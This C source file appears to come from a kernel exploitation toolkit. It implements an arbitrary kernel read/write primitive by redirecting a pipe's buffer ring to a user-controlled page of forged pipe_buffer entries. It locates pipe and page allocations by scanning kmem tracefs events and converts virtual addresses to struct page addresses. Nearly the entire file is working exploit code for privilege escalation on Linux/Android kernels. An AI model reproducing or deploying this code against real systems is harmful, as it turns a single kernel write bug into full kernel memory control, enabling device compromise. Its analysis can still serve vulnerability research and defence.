/* SPDX-License-Identifier: Apache-2.0 */
/*
 * Own-pipe kernel R/W carrier (docs/analysis/pipe-rw-carrier-plan.md).
 *
 * The pipe is ours: `pipe()` creates a `pipe_inode_info`; one 8-byte write of
 * `pipe_inode_info.bufs` installs a user-mapped marker page as the buffer ring.
 * With head=2, tail=1 every read()/write() uses `bufs[1]`, which userspace
 * fills with a crafted `pipe_buffer` (anonymous target page + anon_pipe_buf_ops).
 * No major-10 node, no minor matching, no ambient-open window.
 */
#include "support/pipe_rw.h"

#include <errno.h>
#include <fcntl.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <sys/mman.h>
#include <unistd.h>

#include "support/trace_slide.h"

#define TR TRACE_SLIDE_ROOT

static uint32_t get_u32(const unsigned char *b, size_t o)
{
    uint32_t v;
    memcpy(&v, b + o, 4);
    return v;
}

static uint64_t get_u64(const unsigned char *b, size_t o)
{
    uint64_t v;
    memcpy(&v, b + o, 8);
    return v;
}

static void put_u32(unsigned char *b, size_t o, uint32_t v)
{
    memcpy(b + o, &v, 4);
}

static void put_u64(unsigned char *b, size_t o, uint64_t v)
{
    memcpy(b + o, &v, 8);
}

static int is_kernel_ptr(uint64_t v)
{
    return (v >> 48) == 0xffffULL;
}

int pipe_rw_facts_complete(const struct pipe_rw_facts *f)
{
    return f && f->anon_pipe_buf_ops && f->info_size && f->info_alloc &&
           f->buffer_size && f->ring_bytes && f->struct_page_size &&
           f->page_offset_base && f->vmemmap_start;
}

uint64_t pipe_rw_ops_va(const struct pipe_rw_facts *f)
{
    return f->image_base + f->anon_pipe_buf_ops;
}

uint64_t pipe_rw_direct_of_va(const struct pipe_rw_facts *f, uint64_t va)
{
    uint64_t va_mask;
    uint64_t page_end;

    if (!f->page_offset_base) return 0;
    /* Linear map: [PAGE_OFFSET, PAGE_END), PAGE_END = -(1 << (va_bits - 1)). */
    va_mask = (uint64_t)0 - f->page_offset_base;
    page_end = (uint64_t)0 - (va_mask >> 1);
    if (va >= f->page_offset_base && va < page_end) return va;
    if (f->image_base && f->image_window && va >= f->image_base &&
        va - f->image_base < f->image_window)
    {
        uint64_t off = va - f->image_base;
        uint64_t phys;

        if (f->image_phys_load > (uint64_t)0 - off) return 0;
        phys = f->image_phys_load + off;
        if (phys < f->phys_offset) return 0;
        return (phys - f->phys_offset) | f->page_offset_base;
    }
    return 0;
}

uint64_t pipe_rw_page_of_va(const struct pipe_rw_facts *f, uint64_t va)
{
    uint64_t direct = pipe_rw_direct_of_va(f, va);
    uint64_t rel;

    if (!direct) return 0;
    rel = (direct - f->page_offset_base) >> 12;
    return f->vmemmap_start + rel * (uint64_t)f->struct_page_size;
}

uint64_t pipe_rw_pfn_va(const struct pipe_rw_facts *f, uint64_t pfn)
{
    uint64_t phys = pfn << 12;

    if (phys < f->phys_offset) return 0;
    return (phys - f->phys_offset) | f->page_offset_base;
}

void pipe_rw_put_entry(const struct pipe_rw_facts *f, uint8_t *entry,
                       uint64_t ops_va, uint64_t struct_page, uint32_t offset,
                       uint32_t len, uint32_t flags)
{
    memset(entry, 0, f->buffer_size);
    put_u64(entry, f->buffer_page, struct_page);
    put_u32(entry, f->buffer_offset, offset);
    put_u32(entry, f->buffer_len, len);
    put_u64(entry, f->buffer_ops, ops_va);
    put_u32(entry, f->buffer_flags, flags);
}

int pipe_rw_arm_read(struct pipe_rw *p, uint64_t target_va, uint32_t len)
{
    uint64_t direct = pipe_rw_direct_of_va(&p->facts, target_va);
    uint64_t page;

    if (!direct || !p->marker) return -1;
    page = pipe_rw_page_of_va(&p->facts, target_va);
    if (!page) return -1;
    pipe_rw_put_entry(&p->facts, p->marker + p->facts.buffer_size,
                      p->ops_va, page, (uint32_t)(direct & 0xfffULL), len, 0);
    return 0;
}

int pipe_rw_arm_write(struct pipe_rw *p, uint64_t target_va, uint32_t len)
{
    uint64_t direct = pipe_rw_direct_of_va(&p->facts, target_va);
    uint64_t page;
    uint32_t off;

    if (!direct || !p->marker || len == 0 || len >= 4096) return -1;
    page = pipe_rw_page_of_va(&p->facts, target_va);
    if (!page) return -1;
    off = (uint32_t)(direct & 0xfffULL);
    if ((uint64_t)off + len > 4096) return -1;
    pipe_rw_put_entry(&p->facts, p->marker + p->facts.buffer_size,
                      p->ops_va, page, off, 0, PIPE_RW_FLAG_CAN_MERGE);
    return 0;
}

void pipe_rw_marker_reset(struct pipe_rw *p)
{
    if (p->marker && p->marker_len) memset(p->marker, 0, p->marker_len);
}

int pipe_rw_read(struct pipe_rw *p, uint64_t target, void *out, size_t len)
{
    uint8_t *dst = (uint8_t *)out;
    size_t remain = len;

    while (remain)
    {
        uint64_t direct = pipe_rw_direct_of_va(&p->facts, target);
        uint32_t off;
        size_t room;
        size_t chunk;
        ssize_t r;

        if (!direct) return -1;
        off = (uint32_t)(direct & 0xfffULL);
        room = 4096u - off;
        if (off == 0xfffU)
        {
            /* Cannot leave the entry non-empty reading the last byte alone:
             * read two bytes from off-1 with len=3 (chars=2 < 3). */
            uint8_t tmp[2];

            if (pipe_rw_arm_read(p, target - 1, 3) != 0) return -1;
            r = read(p->pipefd[0], tmp, sizeof(tmp));
            if (r != (ssize_t)sizeof(tmp)) return -1;
            dst[0] = tmp[1];
            dst += 1;
            target += 1;
            remain -= 1;
            continue;
        }
        chunk = remain < room ? remain : room;
        if (chunk == room)
        {
            /* End at a page boundary: leave one byte (len = chars + 1) so
             * pipe_read never consumes/releases the buffer. */
            size_t c = chunk - 1;

            if (c == 0) return -1;
            if (pipe_rw_arm_read(p, target, (uint32_t)(c + 1)) != 0) return -1;
            r = read(p->pipefd[0], dst, c);
            if (r != (ssize_t)c) return -1;
            dst += c;
            target += c;
            remain -= c;
        }
        else
        {
            if (pipe_rw_arm_read(p, target, (uint32_t)(chunk + 1)) != 0)
                return -1;
            r = read(p->pipefd[0], dst, chunk);
            if (r != (ssize_t)chunk) return -1;
            dst += chunk;
            target += chunk;
            remain -= chunk;
        }
    }
    return 0;
}

int pipe_rw_write(struct pipe_rw *p, uint64_t target, const void *in,
                  size_t len)
{
    const uint8_t *src = (const uint8_t *)in;
    size_t remain = len;

    while (remain)
    {
        uint64_t direct = pipe_rw_direct_of_va(&p->facts, target);
        uint32_t off;
        size_t room;
        size_t chunk;
        uint8_t *entry;
        uint32_t len_before;
        ssize_t w;

        if (!direct) return -1;
        off = (uint32_t)(direct & 0xfffULL);
        room = 4096u - off;
        chunk = remain < room ? remain : room;
        /* pipe_write's merge path takes chars = total_len & (PAGE_SIZE-1);
         * a 4096-byte write would see chars == 0 and allocate a buffer. */
        if (chunk >= 4096u) chunk = 4095u;
        if (chunk == 0) return -1;
        if (pipe_rw_arm_write(p, target, (uint32_t)chunk) != 0) return -1;
        entry = p->marker + p->facts.buffer_size;
        len_before = get_u32(entry, p->facts.buffer_len);
        w = write(p->pipefd[1], src, chunk);
        if (w != (ssize_t)chunk) return -1;
        /* A merge updates this entry's len in our page; a non-merge write
         * allocated a fresh slot and left it untouched (silent miss). */
        if (get_u32(entry, p->facts.buffer_len) !=
            len_before + (uint32_t)chunk)
            return -1;
        src += chunk;
        target += chunk;
        remain -= chunk;
    }
    return 0;
}

int pipe_rw_read64(struct pipe_rw *p, uint64_t target, uint64_t *out)
{
    return pipe_rw_read(p, target, out, sizeof(*out));
}

int pipe_rw_write64(struct pipe_rw *p, uint64_t target, uint64_t value)
{
    return pipe_rw_write(p, target, &value, sizeof(value));
}

int pipe_rw_read32(struct pipe_rw *p, uint64_t target, uint32_t *out)
{
    return pipe_rw_read(p, target, out, sizeof(*out));
}

int pipe_rw_write32(struct pipe_rw *p, uint64_t target, uint32_t value)
{
    return pipe_rw_write(p, target, &value, sizeof(value));
}

int pipe_rw_probe(const struct pipe_rw *p)
{
    struct pipe_rw local = *p;
    uint64_t value = 0;

    if (!p->ready || !p->pipe_info) return 0;
    if (pipe_rw_read64(&local, p->pipe_info + p->facts.bufs, &value) != 0)
        return 0;
    return value == p->marker_va;
}

int pipe_rw_restore(struct pipe_rw *p)
{
    if (!p->ready || !p->pipe_info) return -1;
    return pipe_rw_write64(p, p->pipe_info + p->facts.bufs, p->orig_bufs) == 0
               ? 0
               : -1;
}

int pipe_rw_prepare(struct pipe_rw *p, const struct pipe_rw_facts *facts,
                    char *err, size_t errlen)
{
    return pipe_rw_prepare_hinted(p, facts, 0, 0, err, errlen);
}

uint64_t pipe_rw_install_target(const struct pipe_rw *p)
{
    return p->pipe_info + p->facts.bufs;
}

uint64_t pipe_rw_marker_va(const struct pipe_rw *p)
{
    return p->marker_va;
}

uint64_t pipe_rw_marker_magic_va(const struct pipe_rw *p)
{
    return p->marker_va + PIPE_RW_MAGIC_OFF;
}

int pipe_rw_select_candidate(struct pipe_rw *p, int index)
{
    uint64_t va;

    if (index < 0 || index >= p->cand_count) return -1;
    va = pipe_rw_pfn_va(&p->facts, p->cand_pfn[index]);
    if (!va) return -1;
    p->marker_va = va;
    return 0;
}

void pipe_rw_trace_off(struct pipe_rw *p)
{
    struct trace_slide_scope *sc = p->trace_scope;

    if (sc != NULL)
    {
        if (p->trace_kmalloc_on)
        {
            trace_slide_scope_release(sc, TRACE_KMEM_KMALLOC);
            p->trace_kmalloc_on = 0;
        }
        if (p->trace_page_alloc_on)
        {
            trace_slide_scope_release(sc, TRACE_KMEM_MM_PAGE_ALLOC);
            p->trace_page_alloc_on = 0;
        }
        if (p->trace_own_active)
        {
            (void)trace_slide_scope_end(sc);
            p->trace_own_active = 0;
        }
        p->trace_scope = NULL;
    }
    p->event_kmalloc = 0;
    p->event_page_alloc = 0;
}

/* --- tracefs location ------------------------------------------------------ */

static int read_event_id(const char *name, unsigned *out)
{
    char path[160];
    char buf[32];
    int fd;
    ssize_t r;

    snprintf(path, sizeof(path), TR "/events/kmem/%s/id", name);
    fd = open(path, O_RDONLY | O_CLOEXEC);
    if (fd < 0) return -1;
    r = read(fd, buf, sizeof(buf) - 1);
    close(fd);
    if (r <= 0) return -1;
    buf[r] = 0;
    *out = (unsigned)strtoul(buf, NULL, 10);
    return *out ? 0 : -1;
}

static int trace_prepare(struct pipe_rw *p, char *err, size_t errlen)
{
    int rc = 0;
    struct trace_slide_scope *sc = p->trace_scope;

    if (sc == NULL)
    {
        sc = &p->own_scope;
        trace_slide_scope_begin(sc);
        p->trace_own_active = 1;
    }
    p->trace_scope = sc;
    (void)trace_slide_tracing_on(0);
    (void)trace_slide_scope_buffer(sc, TRACE_SLIDE_DEFAULT_KB, &rc);
    (void)trace_slide_clear();
    /* The trigger path is the only one the shell domain can enable an event
     * through. The scope tolerates an already-armed trigger (EEXIST) and
     * shares it by reference count with a caller-provided scope. */
    if (trace_slide_scope_enable(sc, TRACE_KMEM_KMALLOC) == 0)
        p->trace_kmalloc_on = 1;
    if (trace_slide_scope_enable(sc, TRACE_KMEM_MM_PAGE_ALLOC) == 0)
        p->trace_page_alloc_on = 1;
    (void)trace_slide_tracing_on(1);
    if (trace_slide_prime_event() != 0)
    {
        (void)trace_slide_tracing_on(0);
        snprintf(err, errlen, "pipe_rw: rss prime failed errno=%d", errno);
        return -1;
    }
    usleep(2000);
    (void)trace_slide_tracing_on(0);
    (void)trace_slide_clear();
    return 0;
}

static int scan_kmalloc_pairs(const unsigned char *b, size_t n, int pid,
                              const struct pipe_rw_facts *f, int event_id,
                              uint64_t *info_out, uint64_t *ring_out,
                              uint64_t *site_out)
{
    int pairs = 0;
    int have_info = 0;
    uint64_t info = 0, isite = 0;

    for (size_t i = 8; i + 48 <= n; i += 4)
    {
        uint64_t site, ptr, req, alloc;

        if ((int)get_u32(b, i - 4) != pid) continue;
        if (event_id != 0 &&
            (get_u32(b, i - 8) & 0xffffU) != (uint32_t)event_id)
            continue;
        site = get_u64(b, i);
        ptr = get_u64(b, i + 8);
        req = get_u64(b, i + 16);
        alloc = get_u64(b, i + 24);
        if (!is_kernel_ptr(ptr) || !is_kernel_ptr(site)) continue;
        /* bytes_req is the requested size (the struct size); bytes_alloc is
         * the allocator's bucket, which depends on the kernel's kmalloc
         * minimum alignment (arm64 5.10 has no 96/192 buckets: a 176-byte
         * pipe_inode_info lands in kmalloc-256). Accept any bucket that can
         * hold the request instead of one exact allocator size. */
        if (req == (uint64_t)f->info_size &&
            alloc >= (uint64_t)f->info_size)
        {
            have_info = 1;
            info = ptr;
            isite = site;
        }
        else if (req == (uint64_t)f->ring_bytes && have_info)
        {
            if (pairs == 0)
            {
                *info_out = info;
                *ring_out = ptr;
                *site_out = isite;
            }
            pairs++;
            have_info = 0;
            if (pairs >= 4) break;
        }
    }
    return pairs;
}

static int locate_pipe(struct pipe_rw *p, unsigned char *raw, size_t cap,
                       char *err, size_t errlen)
{
    int found = 0;
    uint64_t info = 0, ring = 0, site = 0;
    int nproc;
    static unsigned char filler[4096];
    char ch = 'x', rd = 0;

    (void)trace_slide_tracing_on(0);
    (void)trace_slide_clear();
    if (trace_slide_tracing_on(1) != 0)
    {
        snprintf(err, errlen, "pipe_rw: tracing_on failed errno=%d", errno);
        return -1;
    }
    if (pipe(p->pipefd) != 0)
    {
        (void)trace_slide_tracing_on(0);
        snprintf(err, errlen, "pipe_rw: pipe() failed errno=%d", errno);
        return -1;
    }
    /* Ring state head=2, tail=1 with one live buffer in slot 1 (the pipe's
     * counter slots: bufs[1] for both `tail & mask` and `(head-1) & mask`).
     * Fill that buffer with nonzero filler so a probe read before the install
     * lands returns recognizable bytes and leaves the pipe non-empty. */
    for (size_t i = 0; i < sizeof(filler); i++)
        filler[i] = (unsigned char)(i + 1);
    if (write(p->pipefd[1], &ch, 1) != 1 ||
        read(p->pipefd[0], &rd, 1) != 1 ||
        write(p->pipefd[1], filler, sizeof(filler)) != (ssize_t)sizeof(filler))
    {
        (void)trace_slide_tracing_on(0);
        snprintf(err, errlen, "pipe_rw: pipe setup failed errno=%d", errno);
        return -1;
    }
    usleep(5000);
    (void)trace_slide_tracing_on(0);

    nproc = (int)sysconf(_SC_NPROCESSORS_CONF);
    if (nproc <= 0 || nproc > 32) nproc = 32;
    for (int cpu = 0; cpu < nproc; cpu++)
    {
        long n;
        uint64_t i2 = 0, r2 = 0, s2 = 0;
        int pairs;

        n = trace_slide_read_cpu(cpu, raw, cap);
        if (n <= 0) continue;
        pairs = scan_kmalloc_pairs(raw, (size_t)n, (int)getpid(), &p->facts,
                                   p->event_kmalloc, &i2, &r2, &s2);
        if (pairs > 0)
        {
            found += pairs;
            if (pairs == 1)
            {
                info = i2;
                ring = r2;
                site = s2;
            }
        }
    }
    if (found != 1)
    {
        snprintf(err, errlen,
                 "pipe_rw: pipe allocation locate %s (%d pair(s))",
                 found == 0 ? "found nothing" : "ambiguous", found);
        return -1;
    }
    /* Direct-map plumbing: pipe_inode_info and its ring are heap addresses. */
    if (pipe_rw_direct_of_va(&p->facts, info) != info ||
        pipe_rw_direct_of_va(&p->facts, ring) != ring)
    {
        snprintf(err, errlen,
                 "pipe_rw: pipe objects outside the linear map (%#llx/%#llx)",
                 (unsigned long long)info, (unsigned long long)ring);
        return -1;
    }
    p->pipe_info = info;
    p->orig_bufs = ring;
    (void)site;
    if (fcntl(p->pipefd[0], F_SETFL, O_NONBLOCK) != 0 ||
        fcntl(p->pipefd[1], F_SETFL, O_NONBLOCK) != 0)
    {
        snprintf(err, errlen, "pipe_rw: O_NONBLOCK failed errno=%d", errno);
        return -1;
    }
    return 0;
}

static int locate_marker(struct pipe_rw *p, unsigned char *raw, size_t cap,
                         char *err, size_t errlen)
{
    int nproc;

    p->cand_count = 0;
    (void)trace_slide_tracing_on(0);
    (void)trace_slide_clear();
    if (trace_slide_tracing_on(1) != 0)
    {
        snprintf(err, errlen, "pipe_rw: tracing_on failed errno=%d", errno);
        return -1;
    }
    if (madvise(p->marker, p->marker_len, MADV_DONTNEED) != 0)
    {
        (void)trace_slide_tracing_on(0);
        snprintf(err, errlen, "pipe_rw: madvise failed errno=%d", errno);
        return -1;
    }
    put_u64(p->marker, PIPE_RW_MAGIC_OFF, PIPE_RW_MAGIC);
    __sync_synchronize();
    usleep(5000);
    (void)trace_slide_tracing_on(0);

    nproc = (int)sysconf(_SC_NPROCESSORS_CONF);
    if (nproc <= 0 || nproc > 32) nproc = 32;
    for (int cpu = 0; cpu < nproc; cpu++)
    {
        long n = trace_slide_read_cpu(cpu, raw, cap);

        if (n <= 0) continue;
        for (size_t i = 16; i + 24 <= (size_t)n; i += 4)
        {
            uint64_t pfn, phys;
            int dup = 0;

            if ((get_u32(raw, i - 8) & 0xffffU) !=
                (uint32_t)p->event_page_alloc)
                continue;
            if ((int)get_u32(raw, i - 4) != (int)getpid()) continue;
            pfn = get_u64(raw, i);
            if (get_u32(raw, i + 8) != 0) continue;
            if (pfn >= (1ULL << 30)) continue;
            phys = pfn << 12;
            if (phys < p->facts.phys_offset) continue;
            for (int k = 0; k < p->cand_count; k++)
                if (p->cand_pfn[k] == pfn)
                {
                    dup = 1;
                    break;
                }
            if (dup) continue;
            if (p->cand_count < PIPE_RW_MAX_CANDIDATES)
                p->cand_pfn[p->cand_count++] = pfn;
        }
    }
    if (p->cand_count == 0)
    {
        snprintf(err, errlen, "pipe_rw: marker page fault not found in trace");
        return -1;
    }
    return 0;
}

int pipe_rw_prepare_hinted(struct pipe_rw *p, const struct pipe_rw_facts *facts,
                           unsigned page_alloc_hint, unsigned kmalloc_hint,
                           char *err, size_t errlen)
{
    unsigned char *raw;
    const size_t cap = 1u << 20;
    unsigned id = 0;
    char local_err[256];

    if (err && errlen) err[0] = 0;
    local_err[0] = 0;
    if (!err || !errlen)
    {
        err = local_err;
        errlen = sizeof(local_err);
    }
    {
        struct trace_slide_scope *external_scope = p->trace_scope;

        memset(p, 0, sizeof(*p));
        p->trace_scope = external_scope;
    }
    if (!facts || !pipe_rw_facts_complete(facts))
    {
        snprintf(err, errlen, "pipe_rw: profile pipe facts incomplete");
        return -1;
    }
    p->facts = *facts;
    p->ops_va = pipe_rw_ops_va(facts);
    p->pipefd[0] = -1;
    p->pipefd[1] = -1;
    p->marker_len = 4096;
    p->marker = (uint8_t *)mmap(NULL, p->marker_len, PROT_READ | PROT_WRITE,
                                MAP_PRIVATE | MAP_ANONYMOUS, -1, 0);
    if (p->marker == MAP_FAILED)
    {
        p->marker = NULL;
        snprintf(err, errlen, "pipe_rw: marker mmap failed errno=%d", errno);
        return -1;
    }
    (void)madvise(p->marker, p->marker_len, MADV_DONTFORK);
    /* Pre-fault the page and its page tables outside the trace window. The
     * page is locked only after locate_marker: madvise(MADV_DONTNEED) on a
     * VM_LOCKED range is EINVAL, and the locate window needs that drop. */
    put_u64(p->marker, PIPE_RW_MAGIC_OFF, PIPE_RW_MAGIC);
    raw = (unsigned char *)malloc(cap);
    if (!raw)
    {
        snprintf(err, errlen, "pipe_rw: trace buffer allocation failed");
        return -1;
    }
    if (trace_prepare(p, err, errlen) != 0)
    {
        free(raw);
        return -1;
    }
    if (read_event_id("mm_page_alloc", &id) != 0)
        id = page_alloc_hint;
    if (!id)
    {
        snprintf(err, errlen, "pipe_rw: mm_page_alloc event id unreadable");
        free(raw);
        return -1;
    }
    p->event_page_alloc = (int)id;
    id = 0;
    if (read_event_id("kmalloc", &id) != 0) id = kmalloc_hint;
    if (id) p->event_kmalloc = (int)id;
    if (locate_pipe(p, raw, cap, err, errlen) != 0)
    {
        free(raw);
        return -1;
    }
    if (locate_marker(p, raw, cap, err, errlen) != 0)
    {
        free(raw);
        return -1;
    }
    if (mlock(p->marker, p->marker_len) != 0)
    {
        snprintf(err, errlen, "pipe_rw: mlock failed errno=%d", errno);
        free(raw);
        return -1;
    }
    free(raw);
    /* Compute the marker's real direct-map VA from the candidate list only
     * when it is unambiguous; the callers verify the candidate(s). The first
     * candidate is the nominal marker_va; a caller that verifies a different
     * one updates marker_va after its probe. */
    p->marker_va = pipe_rw_pfn_va(&p->facts, p->cand_pfn[0]);
    if (!p->marker_va)
    {
        snprintf(err, errlen, "pipe_rw: marker candidate %#llx is not RAM",
                 (unsigned long long)p->cand_pfn[0]);
        return -1;
    }
    p->ready = 1;
    return 0;
}
